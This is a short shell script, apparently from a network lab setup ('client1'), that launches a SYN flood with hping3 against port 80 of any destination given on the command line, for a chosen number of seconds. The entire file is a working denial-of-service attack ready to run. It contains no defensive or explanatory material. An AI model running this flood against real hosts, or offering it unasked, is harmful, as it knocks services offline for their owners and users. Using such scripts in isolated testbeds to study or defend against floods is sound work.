#!/bin/sh
# Runs on client1: a SYN flood against port 80 of DST with hping3.
# Usage: sudo ./flood-syn.sh DST SECONDS
DST=${1:?usage: flood-syn.sh DST SECONDS}; SECS=${2:-30}
timeout "$SECS" hping3 -q -S -p 80 --flood "$DST" 2>&1 | tail -3
